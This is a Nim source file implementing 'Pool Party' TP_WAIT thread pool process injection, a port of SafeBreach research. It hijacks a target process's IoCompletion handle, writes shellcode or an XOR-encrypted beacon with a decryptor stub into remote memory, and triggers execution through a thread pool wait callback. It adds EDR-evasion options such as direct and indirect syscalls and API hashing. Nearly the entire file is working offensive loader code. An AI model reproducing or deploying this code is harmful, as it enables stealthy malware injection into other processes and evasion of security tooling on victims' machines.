##[
  Pool Party TP_WAIT - Thread Pool Injection

  SafeBreach Black Hat EU 2023 Research
  Type: ioport (IoCompletion handle hijacking)
  Subtype: wait (TP_WAIT work item)

  Complete 1:1 port from working Nim PoC
  Reference: https://github.com/SafeBreach-Labs/PoolParty
]##

when USE_POOL_PARTY_WAIT:
  # MINIMAL context stub - stack alignment only, NO register zeroing
  proc buildContextInitStub(beaconAddr: PVOID): seq[byte] =
    var stub = newSeq[byte](60); var i = 0
    stub[i] = 0x53; i.inc; stub[i] = 0x55; i.inc; stub[i] = 0x56; i.inc; stub[i] = 0x57; i.inc
    stub[i] = 0x41; stub[i+1] = 0x54; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x55; i.inc(2)
    stub[i] = 0x41; stub[i+1] = 0x56; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x57; i.inc(2)
    stub[i] = 0x48; stub[i+1] = 0x89; stub[i+2] = 0xE5; i.inc(3)
    stub[i] = 0x48; stub[i+1] = 0x83; stub[i+2] = 0xE4; stub[i+3] = 0xF0; i.inc(4)
    stub[i] = 0x48; stub[i+1] = 0x83; stub[i+2] = 0xEC; stub[i+3] = 0x28; i.inc(4)
    stub[i] = 0x48; stub[i+1] = 0xB8; i.inc(2); copyMem(addr stub[i], unsafeAddr beaconAddr, 8); i.inc(8)
    stub[i] = 0xFF; stub[i+1] = 0xD0; i.inc(2)
    stub[i] = 0x48; stub[i+1] = 0x89; stub[i+2] = 0xEC; i.inc(3); stub[i] = 0x41; stub[i+1] = 0x5F; i.inc(2)
    stub[i] = 0x41; stub[i+1] = 0x5E; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x5D; i.inc(2)
    stub[i] = 0x41; stub[i+1] = 0x5C; i.inc(2); stub[i] = 0x5F; i.inc; stub[i] = 0x5E; i.inc
    stub[i] = 0x5D; i.inc; stub[i] = 0x5B; i.inc; stub[i] = 0xC3; i.inc
    stub.setLen(i); return stub

  #[
    Helper Templates
  ]#
  template WIN32_ERR_POOL_PARTY(s: string) =
    when defined(debugPoolParty):
      echo "[!] ", s, " Failed With Error: ", GetLastError()

  template NTAPI_ERR_POOL_PARTY(a: string, s: NTSTATUS) =
    when defined(debugPoolParty):
      echo "[!] ", a, " Failed With Status: 0x", s.toHex

  template label(name, body) =
    {.emit: astToStr(name) & ":".}
    body

  template goto(name) =
    {.emit: "goto " & astToStr(name) & ";".}

  #[
    CRT usage
  ]#
  proc wcsncmp(string1, string2: pointer, count: int): int {.stdcall, importc:"wcsncmp", header:"<string.h>".}
  proc wcslen(string1: pointer): int {.stdcall, importc:"wcslen", header:"<string.h>".}

  #[
    Process Handle Objects
  ]#
  type
    PROCESS_HANDLE_TABLE_ENTRY_INFO* {.pure.} = object
      HandleValue*: HANDLE
      HandleCount*: ULONG_PTR
      PointerCount*: ULONG_PTR
      GrantedAccess*: ACCESS_MASK
      ObjectTypeIndex*: ULONG
      HandleAttributes*: ULONG
      Reserved*: ULONG
    PPROCESS_HANDLE_TABLE_ENTRY_INFO* = ptr PROCESS_HANDLE_TABLE_ENTRY_INFO

    PROCESS_HANDLE_SNAPSHOT_INFORMATION* {.pure.} = object
      NumberOfHandles*: ULONG_PTR
      Reserved*: ULONG_PTR
      Handles*: array[ANYSIZE_ARRAY, PROCESS_HANDLE_TABLE_ENTRY_INFO]
    PPROCESS_HANDLE_SNAPSHOT_INFORMATION* = ptr PROCESS_HANDLE_SNAPSHOT_INFORMATION

  #[
    Worker Factory Constants
  ]#
  const WORKER_FACTORY_RELEASE_WORKER* = 0x1
  const WORKER_FACTORY_WAIT* = 0x2
  const WORKER_FACTORY_SET_INFORMATION* = 0x4
  const WORKER_FACTORY_QUERY_INFORMATION* = 0x8
  const WORKER_FACTORY_READY_WORKER* = 0x10
  const WORKER_FACTORY_SHUTDOWN* = 0x20
  const WORKER_FACTORY_ALL_ACCESS* = STANDARD_RIGHTS_REQUIRED or WORKER_FACTORY_RELEASE_WORKER or WORKER_FACTORY_WAIT or WORKER_FACTORY_SET_INFORMATION or WORKER_FACTORY_QUERY_INFORMATION or WORKER_FACTORY_READY_WORKER or WORKER_FACTORY_SHUTDOWN

  #[
    Thread Pool Types
  ]#
  type
    TP_TASK_CALLBACKS* {.pure.} = object
      ExecuteCallback*: PVOID
      Unposted*: PVOID
    PTP_TASK_CALLBACKS* = ptr TP_TASK_CALLBACKS

    TP_TASK* {.pure.} = object
      Callbacks*: PTP_TASK_CALLBACKS
      NumaNode*: UINT32
      IdealProcessor*: UINT8
      Padding_242*: array[3, CHAR]
      ListEntry*: LIST_ENTRY
    PTP_TASK* = ptr TP_TASK

    TPP_REFCOUNT* {.pure.} = object
      Refcount*: INT32
    PTPP_REFCOUNT* = ptr TPP_REFCOUNT

    TPP_CALLER* {.pure.} = object
      ReturnAddress*: PVOID
    PTPP_CALLER* = ptr TPP_CALLER

    TP_DIRECT* {.pure.} = object
      Task*: TP_TASK
      Lock: UINT64
      IoCompletionInformationList*: LIST_ENTRY
      Callback*: PVOID
      NumNode*: UINT32
      IdealProcessor*: UINT8
      Padding*: array[3, CHAR]
    PTP_DIRECT* = ptr TP_DIRECT

    TPP_TIMER_SUBQUEUE* {.pure.} = object
      Expiration*: INT64
      WindowStart*: TPP_PH
      WindowEnd*: TPP_PH
      Timer*: PVOID
      TimerPkt*: PVOID
      Direct*: TP_DIRECT
      ExpirationWindow*: UINT32
      Padding: array[1, INT32]
    PTPP_TIMER_SUBQUEUE* = ptr TPP_TIMER_SUBQUEUE

    TPP_TIMER_QUEUE* {.pure.} = object
      Lock*: RTL_SRWLOCK
      AbsoluteQueue*: TPP_TIMER_SUBQUEUE
      RelativeQueue*: TPP_TIMER_SUBQUEUE
      AllocatedTimerCount*: INT32
      Padding: array[1, INT32]
    PTPP_TIMER_QUEUE* = ptr TPP_TIMER_QUEUE

    TPP_NUMA_NODE* {.pure.} = object
      WorkerCount*: INT32
    PTPP_NUMA_NODE* = ptr TPP_NUMA_NODE

    TPP_POOL_QUEUE_STATE_UNION1* {.pure.} = object
      RunningThreadGoal* {.bitsize:16.}: int32
      PendingReleaseCount* {.bitsize:16.}: uint32
      QueueLength*: uint32

    TPP_POOL_QUEUE_STATE* {.pure, union.} = object
      Exchange*: int
      Union_1*: TPP_POOL_QUEUE_STATE_UNION1
    PTPP_POOL_QUEUE_STATE* = ptr TPP_POOL_QUEUE_STATE

    TPP_QUEUE* {.pure.} = object
      Queue*: LIST_ENTRY
      Lock*: RTL_SRWLOCK
    PTPP_QUEUE* = ptr TPP_QUEUE

    FULL_TP_POOL_UNION_1* {.pure, union.} = object
      Union_1*: TPP_POOL_QUEUE_STATE

    FULL_TP_POOL* {.pure.} = object
      Refcount*: TPP_REFCOUNT
      Padding_239*: LONG
      QueueState*: FULL_TP_POOL_UNION_1
      TaskQueue*: array[3, PTPP_QUEUE]
      NumaNode*: PTPP_NUMA_NODE
      ProximityInfo*: PGROUP_AFFINITY
      WorkerFactory*: PVOID
      CompletionPort*: PVOID
      Lock*: RTL_SRWLOCK
      PoolObjectList*: LIST_ENTRY
      WorkerList*: LIST_ENTRY
      TimerQueue*: TPP_TIMER_QUEUE
      ShutdownLock*: RTL_SRWLOCK
      ShutdownInitiated*: UINT8
      Release*: UINT8
      PoolFlags*: UINT16
      Padding_240*: LONG
      PoolLinks*: LIST_ENTRY
      AllocCaller*: TPP_CALLER
      ReleaseCaller*: TPP_CALLER
      AvailableWorkerCount*: INT32
      LongRunningWorkerCount*: INT32
      LastProcCount*: UINT32
      NodeStatus*: INT32
      BindingCount*: INT32
      CallbackChecksDisabled* {.bitsize:1.}: UINT32
      TrimTarget* {.bitsize:11.}: UINT32
      TrimmedThrdCount* {.bitsize:11.}: UINT32
      SelectedCpuSetCount*: UINT32
      Padding_241*: LONG
      TrimComplete*: RTL_CONDITION_VARIABLE
      TrimmedWorkerList*: LIST_ENTRY
    PFULL_TP_POOL* = ptr FULL_TP_POOL

    ALPC_WORK_ON_BEHALF_TICKET* {.pure.} = object
      ThreadId*: UINT32
      ThreadCreationTimeLow*: UINT32
    PALPC_WORK_ON_BEHALF_TICKET* = ptr ALPC_WORK_ON_BEHALF_TICKET

    TPP_WORK_STATE_UNION1* {.pure, union.} = object
      Exchange*: INT32
      Insertable* {.bitsize:1.}: UINT32
      PendingCallbackCount* {.bitsize:31.}: UINT32

    TPP_WORK_STATE* {.pure.} = object
      Union_1*: TPP_WORK_STATE_UNION1
    PTPP_WORK_STATE* = ptr TPP_WORK_STATE

    TPP_ITE_WAITER* {.pure.} = object
      Next*: ptr TPP_ITE_WAITER
      ThreadId*: PVOID
    PTPP_ITE_WAITER* = ptr TPP_ITE_WAITER

    TPP_PH_LINKS* {.pure.} = object
      Siblings*: LIST_ENTRY
      Children*: LIST_ENTRY
      Key*: INT64
    PTPP_PH_LINKS* = ptr TPP_PH_LINKS

    TPP_ITE* {.pure.} = object
      First*: PTPP_ITE_WAITER
    PTPP_ITE* = ptr TPP_ITE

    TPP_PH* {.pure.} = object
      Root*: PTPP_PH_LINKS
    PTPP_PH* = ptr TPP_PH

    TPP_FLAGS_COUNT_UNION1* {.pure, union.} = object
      Count* {.bitsize:60.}: UINT64
      Flags* {.bitsize:4.}: UINT64
      Data*: INT64

    TPP_FLAGS_COUNT* {.pure.} = object
      Union_1*: TPP_FLAGS_COUNT_UNION1
    PTPP_FLAGS_COUNT* = ptr TPP_FLAGS_COUNT

    TPP_BARRIER* {.pure.} = object
      Ptr*: TPP_FLAGS_COUNT
      WaitLock*: RTL_SRWLOCK
      WaitList*: TPP_ITE
    PTPP_BARRIER* = ptr TPP_BARRIER

    TPP_CLEANUP_GROUP_MEMBER_UNION1* {.pure, union.} = object
      Callback*: PVOID
      WorkCallback*: PVOID
      SimpleCallback*: PVOID
      WaitCallback*: PVOID
      IoCallback*: PVOID
      AlpcCallback*: PVOID
      AlpcCallbackEx*: PVOID
      JobCallback*: PVOID

    TPP_CLEANUP_GROUP_MEMBER_UNION2* {.pure, union.} = object
      Flags*: INT32
      LongFunction* {.bitsize:1.}: INT32
      Persistent* {.bitsize:1.}: INT32
      UnusedPublic* {.bitsize:14.}: INT32
      Release* {.bitsize:1.}: INT32
      CleanupGroupReleased* {.bitsize:1.}: INT32
      InCleanupGroupCleanupList* {.bitsize:1.}: INT32
      UnusedPrivate* {.bitsize:13.}: INT32

    TP_CLEANUP_GROUP* {.pure.} = object
      Refcount*: TPP_REFCOUNT
      Released*: INT32
      MemberLock*: RTL_SRWLOCK
      MemberList*: LIST_ENTRY
      Barrier*: TPP_BARRIER
      CleanupLock*: RTL_SRWLOCK
      CleanupList*: LIST_ENTRY
    PTP_CLEANUP_GROUP* = ptr TP_CLEANUP_GROUP

    TPP_CLEANUP_GROUP_MEMBER* {.pure.} = object
      Refcount*: TPP_REFCOUNT
      Padding_233*: LONG
      VFuncs*: PVOID
      CleanupGroup*: PTP_CLEANUP_GROUP
      CleanupGroupCancelCallback*: PVOID
      FinalizationCallback*: PVOID
      CleanupGroupMemberLinks*: LIST_ENTRY
      CallbackBarrier*: TPP_BARRIER
      Union_1*: TPP_CLEANUP_GROUP_MEMBER_UNION1
      Context*: PVOID
      ActivationContext*: PVOID
      SubProcessTag*: PVOID
      ActivityId*: GUID
      WorkOnBehalfTicket*: ALPC_WORK_ON_BEHALF_TICKET
      RaceDll*: PVOID
      Pool*: PFULL_TP_POOL
      PoolObjectLinks*: LIST_ENTRY
      Union_2*: TPP_CLEANUP_GROUP_MEMBER_UNION2
      Padding_234*: LONG
      AllocCaller*: TPP_CALLER
      ReleaseCaller*: TPP_CALLER
      CallbackPriority*: TP_CALLBACK_PRIORITY
      Padding*: array[1, INT32]
    PTPP_CLEANUP_GROUP_MEMBER* = ptr TPP_CLEANUP_GROUP_MEMBER

    FULL_TP_WORK* {.pure.} = object
      CleanupGroupMember*: TPP_CLEANUP_GROUP_MEMBER
      Task*: TP_TASK
      WorkState*: TPP_WORK_STATE
      Padding*: array[1, INT32]
    PFULL_TP_WORK* = ptr FULL_TP_WORK

    FULL_TP_TIMER_UNION_1* {.pure, union.} = object
      WindowEndLinks*: TPP_PH_LINKS
      ExpirationLinks*: LIST_ENTRY

    FULL_TP_TIMER_UNION_2* {.pure, union.} = object
      TimerStatus*: UINT8
      InQueue* {.bitsize:1.}: UINT8
      Absolute* {.bitsize:1.}: UINT8
      Cancelled* {.bitsize:1.}: UINT8

    FULL_TP_TIMER* {.pure.} = object
      Work*: FULL_TP_WORK
      Lock*: RTL_SRWLOCK
      Union_1*: FULL_TP_TIMER_UNION_1
      WindowStartLinks*: TPP_PH_LINKS
      DueTime*: INT64
      Ite*: TPP_ITE
      Window*: UINT32
      Period*: UINT32
      Inserted*: UINT8
      WaitTimer*: UINT8
      Union_2*: FULL_TP_TIMER_UNION_2
      BlockInsert*: UINT8
      Padding*: array[1, INT32]
    PFULL_TP_TIMER* = ptr FULL_TP_TIMER

    FULL_TP_WAIT_UNION_1_UNION_1* {.pure, union.} = object
      AllFlags*: UINT8
      NextWaitActive* {.bitsize:1.}: UINT8
      NextTimeoutActive* {.bitsize:1.}: UINT8
      CallbackCounter* {.bitsize:1.}: UINT8
      Spare* {.bitsize:5.}: UINT8

    FULL_TP_WAIT_UNION_1* {.pure, union.} = object
      Union_1*: FULL_TP_WAIT_UNION_1_UNION_1

    FULL_TP_WAIT* {.pure.} = object
      Timer*: FULL_TP_TIMER
      Handle*: PVOID
      WaitPkt*: PVOID
      NextWaitHandle*: PVOID
      NextWaitTimeout*: LARGE_INTEGER
      Direct*: TP_DIRECT
      WaitFlags*: FULL_TP_WAIT_UNION_1
      Padding*: array[7, CHAR]
    PFULL_TP_WAIT* = ptr FULL_TP_WAIT

  #[
    Generic Objects
  ]#
  type
    PUBLIC_OBJECT_TYPE_INFORMATION* {.pure.} = object
      TypeName*: UNICODE_STRING
      Reserved*: array[22, ULONG]
    PPUBLIC_OBJECT_TYPE_INFORMATION* = ptr PUBLIC_OBJECT_TYPE_INFORMATION

  #[
    Public Functions
  ]#
  proc hijackProcessHandle*(tProcess: HANDLE, typeName: LPWSTR, desiredAccess: uint): HANDLE =
    var
      pProcessSnapshotInfo: PPROCESS_HANDLE_SNAPSHOT_INFORMATION
      objectInfo: PPUBLIC_OBJECT_TYPE_INFORMATION
      objectTypeReturnLen: uint
      totalHandles, handleInfoSize: int
      hjStatus: NTSTATUS
      duplicatedHandle: HANDLE

    when defined(debugPoolParty):
      echo "[&] Attempting to hijack handle of type ", cast[WideCString](typeName)

    if GetProcessHandleCount(tProcess, cast[PDWORD](totalHandles.addr)) == 0:
      WIN32_ERR_POOL_PARTY("GetProcessHandleCount")
      duplicatedHandle = cast[HANDLE](-1)
      goto endOfHijackProcessHandle

    handleInfoSize = sizeof(PROCESS_HANDLE_SNAPSHOT_INFORMATION) + ((totalHandles + 15) * sizeof(PROCESS_HANDLE_TABLE_ENTRY_INFO))

    pProcessSnapshotInfo = cast[PPROCESS_HANDLE_SNAPSHOT_INFORMATION](HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, handleInfoSize))
    if pProcessSnapshotInfo == nil:
      WIN32_ERR_POOL_PARTY("HeapAlloc")
      duplicatedHandle = cast[HANDLE](-1)
      goto endOfHijackProcessHandle

    # Use syscall wrapper for NtQueryInformationProcess
    hjStatus = NtQueryInformationProcess(tProcess, 51.ULONG, cast[PVOID](pProcessSnapshotInfo), handleInfoSize.ULONG, NULL)
    if not NT_SUCCESS(hjStatus):
      # We ignore the error
      discard

    var pProcSnapHandles = cast[ptr UncheckedArray[PROCESS_HANDLE_TABLE_ENTRY_INFO]](pProcessSnapshotInfo.Handles.addr)
    for i in 0 ..< pProcessSnapshotInfo.NumberOfHandles:
      # Use syscall wrapper for NtDuplicateObject
      hjStatus = NtDuplicateObject(tProcess, pProcSnapHandles[i].HandleValue, GetCurrentProcess(), duplicatedHandle.addr, desiredAccess.ACCESS_MASK, 0.ULONG, 0.ULONG)
      if NT_SUCCESS(hjStatus):
        # Use syscall wrapper for NtQueryObject
        hjStatus = NtQueryObject(duplicatedHandle, objectTypeInformation, cast[PVOID](0), 0.ULONG, cast[PULONG](objectTypeReturnLen.addr))
        if hjStatus != STATUS_INFO_LENGTH_MISMATCH:
          NTAPI_ERR_POOL_PARTY("NtQueryObject", hjStatus)

        objectInfo = cast[PPUBLIC_OBJECT_TYPE_INFORMATION](HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, objectTypeReturnLen.SIZE_T))
        if objectInfo == nil:
          break

        hjStatus = NtQueryObject(duplicatedHandle, objectTypeInformation, cast[PVOID](objectInfo), objectTypeReturnLen.ULONG, cast[PULONG](0))
        if not NT_SUCCESS(hjStatus):
          discard
        else:
          if wcsncmp(typeName, objectInfo.TypeName.Buffer, wcslen(typeName)) != 0:
            continue
          else:
            when defined(debugPoolParty):
              echo " \\__> [+] Found \"", cast[WideCString](objectInfo.TypeName.Buffer), "\" handle! Hijacking successful."
            break

        HeapFree(GetProcessHeap(), 0, objectInfo)

    label endOfHijackProcessHandle:
      if pProcessSnapshotInfo != nil:
        HeapFree(GetProcessHeap(), 0, pProcessSnapshotInfo)
      if objectInfo != nil:
        HeapFree(GetProcessHeap(), 0, objectInfo)
      return duplicatedHandle

  # Helper function
  proc hijackProcessIoPort*(processHandle: HANDLE): HANDLE =
    let target = newWideCString("IoCompletion")
    return hijackProcessHandle(processHandle, cast[LPWSTR](target[0].addr), IO_COMPLETION_ALL_ACCESS)

  # Main injection function
  proc poolPartyWaitRemote*(tProcess: HANDLE, pAddress: PVOID, hIoPort: HANDLE): bool =
    var
      pTpWait: PFULL_TP_WAIT
      remoteTpWait, remoteTpDirect: PVOID
      hEvent: HANDLE
      status: NTSTATUS
      callbackAddr: PVOID = pAddress  # Default to raw shellcode address

    # When not using Caro-Inline, wrap the beacon with context initialization stub
    # This provides clean thread context (aligned stack, zeroed registers, shadow space)
    when not USE_CARO_INLINE:
      when defined(VERBOSE):
        echo "[*] Wrapping shellcode with context initialization stub"

      # Build context init stub (beacon is at pAddress in remote process)
      let contextStub = buildContextInitStub(pAddress)

      # Allocate memory for context stub in remote process
      let stubAddr = VirtualAllocEx(tProcess, NULL, cast[SIZE_T](contextStub.len), MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READ)
      if stubAddr == nil:
        WIN32_ERR_POOL_PARTY("VirtualAllocEx [ContextStub]")
        return false

      # Write context stub to remote process
      if WriteProcessMemory(tProcess, stubAddr, unsafeAddr contextStub[0], cast[SIZE_T](contextStub.len), NULL) == 0:
        WIN32_ERR_POOL_PARTY("WriteProcessMemory [ContextStub]")
        return false

      when defined(VERBOSE):
        echo &"[+] Context stub allocated at {cast[ULONGLONG](stubAddr):#x}"

      # Use context stub as callback (it will call the beacon)
      callbackAddr = stubAddr
    else:
      when defined(VERBOSE):
        echo "[*] Using Caro-Inline stub (already has context init)"

    # Create a TP_WAIT object that will trigger our callback once an asynchronous event is interacted with, such as SetEvent
    pTpWait = cast[PFULL_TP_WAIT](CreateThreadpoolWait(
      cast[PTP_WAIT_CALLBACK](callbackAddr), NULL, NULL
    ))
    if pTpWait == nil:
      WIN32_ERR_POOL_PARTY("CreateThreadpoolWait")
      return false

    # Allocate and write memory into the process for the TP_WAIT callback object
    remoteTpWait = VirtualAllocEx(tProcess, NULL, sizeof(FULL_TP_WAIT), MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
    if remoteTpWait == nil:
      WIN32_ERR_POOL_PARTY("VirtualAllocEx [1]")
      return false

    if WriteProcessMemory(tProcess, remoteTpWait, pTpWait, sizeof(FULL_TP_WAIT), NULL) == 0:
      WIN32_ERR_POOL_PARTY("WriteProcessMemory [FULL_TP_WAIT]")
      return false

    # Do the same for a TP_DIRECT object, This is a helper object used to trigger the actual callback once an IO packet is sent.
    remoteTpDirect = VirtualAllocEx(tProcess, NULL, sizeof(TP_DIRECT), MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
    if remoteTpDirect == nil:
      WIN32_ERR_POOL_PARTY("VirtualAllocEx [2]")
      return false

    if WriteProcessMemory(tProcess, remoteTpDirect, (pTpWait.Direct).addr, sizeof(TP_DIRECT), NULL) == 0:
      WIN32_ERR_POOL_PARTY("WriteProcessMemory [TP_DIRECT]")
      return false

    # Create event object
    let msg = newWideCString("m4ul3r event object".cstring)
    hEvent = CreateEventW(NULL, FALSE, FALSE, cast[LPCWSTR](msg[0].addr))
    if hEvent == 0:
      WIN32_ERR_POOL_PARTY("CreateEventW")
      return false

    # Call NtAssociateWaitCompletionPacket via syscall wrapper (uses indirect/direct syscalls or WinAPI fallback)
    status = NtAssociateWaitCompletionPacket(
      cast[HANDLE](pTpWait.WaitPkt), # This wait packet is associated with the shellcode
      hIoPort,                       # Where to send this packet once event is signaled
      hEvent,                        # The event in question
      remoteTpDirect,                # The helper object or key that gets looked at when a signal occurs
      remoteTpWait,                  # The actual callback
      0, 0, NULL
    )
    if not NT_SUCCESS(status):
      NTAPI_ERR_POOL_PARTY("NtAssociateWaitCompletionPacket", status)
      return false

    SetEvent(hEvent)

    return true

  # Pool Party + Caro-Kann XOR2: Inline-generated decryptor stub with TP_WAIT
  when USE_CARO_INLINE:
    proc poolPartyCaroKannXor2Remote*(hProcess: HANDLE,
                                      shellcode: seq[byte],
                                      xorKey: uint32,
                                      sleepMs: uint32): bool =
      ## Pool Party + Caro-XOR2: TP_WAIT thread pool with inline encrypted stub
      ## Two-stage memory layout: RW encrypted shellcode + RX decryptor stub
      when defined(VERBOSE):
        echo "[*] Pool Party + Caro-Kann XOR2 mode"
        echo &"[*] XOR key: 0x{xorKey.toHex()}"
        echo &"[*] Sleep time: {sleepMs}ms"
        echo &"[*] Shellcode size: {shellcode.len} bytes"

      # Step 1: Encrypt shellcode with XOR32
      let encryptedShellcode = xorEncrypt32(shellcode, xorKey)
      when defined(VERBOSE):
        echo &"[+] XOR32 encrypted {shellcode.len} bytes with key 0x{xorKey.toHex()}"
        echo &"[+] Shellcode encrypted ({encryptedShellcode.len} bytes)"

      # Step 2: Allocate RW memory in target process for encrypted shellcode
      var payloadAddr: PVOID = nil
      var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        let status1 = NtAllocateVirtualMemory(
          hProcess,
          addr payloadAddr,
          0,
          addr payloadSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if status1 != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory (payload) failed: 0x{status1:08X}"
          return false
      else:
        payloadAddr = VirtualAllocEx(hProcess, nil, payloadSize,
                                     MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if payloadAddr == nil:
          when defined(VERBOSE):
            echo "[!] VirtualAllocEx (payload) failed"
          return false

      when defined(VERBOSE):
        echo &"[+] Allocated {payloadSize} bytes for encrypted shellcode at 0x{cast[uint64](payloadAddr).toHex()}"

      # Step 3: Write encrypted shellcode to target process
      var bytesWritten: SIZE_T
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        let status2 = NtWriteVirtualMemory(
          hProcess,
          payloadAddr,
          unsafeAddr encryptedShellcode[0],
          payloadSize,
          addr bytesWritten
        )
        if status2 != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (payload) failed: 0x{status2:08X}"
          return false
      else:
        if WriteProcessMemory(hProcess, payloadAddr, unsafeAddr encryptedShellcode[0],
                             payloadSize, addr bytesWritten) == 0:
          when defined(VERBOSE):
            echo "[!] WriteProcessMemory (payload) failed"
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote {bytesWritten} bytes of encrypted shellcode"

      # Step 4: Get function addresses for stub generation (valid in remote process)
      when defined(iatHashing):
        let sleepAddr = cast[pointer](getSleep())
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          # Use direct call for ntdll APIs
          let ntProtectAddr = cast[pointer](GetProcAddress(
            GetModuleHandleA("ntdll.dll"),
            "NtProtectVirtualMemory"
          ))
        else:
          let ntProtectAddr = cast[pointer](getVirtualProtect())
      else:
        let sleepAddr = cast[pointer](GetProcAddress(
          GetModuleHandleA("kernel32.dll"),
          "Sleep"
        ))
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let ntProtectAddr = cast[pointer](GetProcAddress(
            GetModuleHandleA("ntdll.dll"),
            "NtProtectVirtualMemory"
          ))
        else:
          let ntProtectAddr = cast[pointer](GetProcAddress(
            GetModuleHandleA("kernel32.dll"),
            "VirtualProtect"
          ))

      # Step 5: Generate inline Caro-Kann decryptor stub
      let stubData = generateCaroKannStub(
        shellcodeAddr = payloadAddr,
        shellcodeSize = encryptedShellcode.len,
        xorKey = xorKey,
        sleepTime = cast[DWORD](sleepMs),
        sleepAddr = sleepAddr,
        ntProtectAddr = ntProtectAddr
      )

      when defined(VERBOSE):
        echo &"[+] Generated inline Caro-Kann stub: {stubData.len} bytes"

      # Step 6: Allocate RX memory in target process for stub
      var stubAddr: PVOID = nil
      var stubSize: SIZE_T = cast[SIZE_T](stubData.len)

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        let status3 = NtAllocateVirtualMemory(
          hProcess,
          addr stubAddr,
          0,
          addr stubSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_EXECUTE_READ
        )
        if status3 != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory (stub) failed: 0x{status3:08X}"
          return false
      else:
        stubAddr = VirtualAllocEx(hProcess, nil, stubSize,
                                 MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READ)
        if stubAddr == nil:
          when defined(VERBOSE):
            echo "[!] VirtualAllocEx (stub) failed"
          return false

      when defined(VERBOSE):
        echo &"[+] Allocated {stubSize} bytes for stub at 0x{cast[uint64](stubAddr).toHex()}"

      # Step 7: Temporarily change stub memory to RW for writing
      var oldProtect: ULONG
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var tempSize = stubSize
        let status4 = NtProtectVirtualMemory(
          hProcess,
          addr stubAddr,
          addr tempSize,
          PAGE_READWRITE,
          addr oldProtect
        )
        if status4 != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory (RW) failed: 0x{status4:08X}"
          return false
      else:
        if VirtualProtectEx(hProcess, stubAddr, stubSize,
                           PAGE_READWRITE, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtectEx (RW) failed"
          return false

      # Step 8: Write stub to target process
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        let status5 = NtWriteVirtualMemory(
          hProcess,
          stubAddr,
          unsafeAddr stubData[0],
          stubSize,
          addr bytesWritten
        )
        if status5 != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (stub) failed: 0x{status5:08X}"
          return false
      else:
        if WriteProcessMemory(hProcess, stubAddr, unsafeAddr stubData[0],
                             stubSize, addr bytesWritten) == 0:
          when defined(VERBOSE):
            echo "[!] WriteProcessMemory (stub) failed"
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote {bytesWritten} bytes of stub"

      # Step 9: Restore stub protection to RX
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var tempSize2 = stubSize
        var dummy: ULONG
        let status6 = NtProtectVirtualMemory(
          hProcess,
          addr stubAddr,
          addr tempSize2,
          oldProtect,
          addr dummy
        )
        if status6 != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory (restore) failed: 0x{status6:08X}"
          return false
      else:
        var dummy: ULONG
        if VirtualProtectEx(hProcess, stubAddr, stubSize,
                           oldProtect, addr dummy) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtectEx (restore) failed"
          return false

      when defined(VERBOSE):
        echo "[+] Stub protection restored to RX"

      # Step 10: Hijack IoCompletion port
      let hIoPort = hijackProcessIoPort(hProcess)
      if hIoPort == 0:
        when defined(VERBOSE):
          echo "[!] Failed to hijack IoCompletion port"
        return false

      when defined(VERBOSE):
        echo &"[+] Hijacked IoCompletion port: 0x{cast[uint64](hIoPort).toHex()}"

      # Step 11: Inject via TP_WAIT (callback points to Caro-Kann stub, not shellcode!)
      if not poolPartyWaitRemote(hProcess, stubAddr, hIoPort):
        when defined(VERBOSE):
          echo "[!] Pool Party TP_WAIT injection failed"
        return false

      when defined(VERBOSE):
        echo "[+] Pool Party + Caro-Kann XOR2 injection complete"
        echo &"[*] Stub will Sleep({sleepMs}ms), decrypt, change to RX, execute"

      return true
